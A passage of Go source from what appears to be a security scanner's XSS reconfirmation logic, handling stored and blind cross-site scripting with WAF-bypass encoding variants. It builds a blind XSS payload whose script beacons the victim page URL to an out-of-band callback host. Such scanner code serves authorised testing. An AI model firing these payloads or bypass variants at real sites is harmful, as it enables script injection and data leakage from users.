		if enc := proofField(cd.Proof, "encoding="); enc != "" && enc != "plain" {
			variant = waf.VariantByID(enc)
		}
		_, landed := xssBypassForms(storedPayload, variant.ID)
		res := xssDeepSendVariant(c, c.Scope, pt, storedPayload, variant, true)
		if res == nil {
			return false, "stored re-submit failed"
		}
		_, viewRes, err := fetchProbe(c, c.Scope, view)
		if err != nil || viewRes == nil {
			return false, "view re-fetch failed"
		}
		if xssRenderable(viewRes) && xssPayloadLanded(viewRes.Body, landed, marker) {
			return true, "reproduced: submitted payload renders in an executable context on the view page again"
		}
		if strings.Contains(viewRes.Body, landed) {
			return false, "needs-review: signal not reproduced live - payload persists verbatim in the view response but rendering is unproven (JSON/escaped/enclosed echo, 1/2 signals); rendering page or JS beacon required"
		}
		return false, "submitted payload not returned by the view page on re-probe"
	case "blind":
		oastURL, _ := core.ResolveOASTURL(c.Scope.OASTURL)
		if oastURL == "" {
			return false, "no OAST URL configured — cannot reconfirm"
		}
		if err := oast.Valid(oastURL, c.Scope.Target); err != nil {
			return false, "oast_url invalid: " + err.Error()
		}
		tok := oast.PointToken("b1")
		beaconTok := oast.PointToken("b2")
		blindPayload := `<img src="` + oast.MarkerURL(oastURL, tok) + `"><script>new Image().src="` +
			oast.MarkerURL(oastURL, beaconTok) + `?u="+encodeURIComponent(location.href)</script>`
		res := xssDeepSend(c, c.Scope, pt, blindPayload, true)
		if res == nil {
			return false, "blind re-submit failed"
		}
		if hit, _ := oast.WaitForHit(oastURL, beaconTok, c.Scope.OASTLogPaths, 15*time.Second); hit != nil {
			return true, "reproduced: blind XSS JS beacon observed rung=executed | " + hit.Evidence()
		}
		if hit, _ := oast.WaitForHit(oastURL, tok, c.Scope.OASTLogPaths, 3*time.Second); hit != nil {
			return false, "needs-review: signal not reproduced live - blind XSS fetch callback observed rung=fetch-only (execution unproven, 1/2 signals); JS beacon required | " + hit.Evidence()
		}
		return false, "no OAST callback for the fresh token (record stays pending for late-poll)"
	default:
		return false, "unknown XSS scenario " + scenario
	}
}
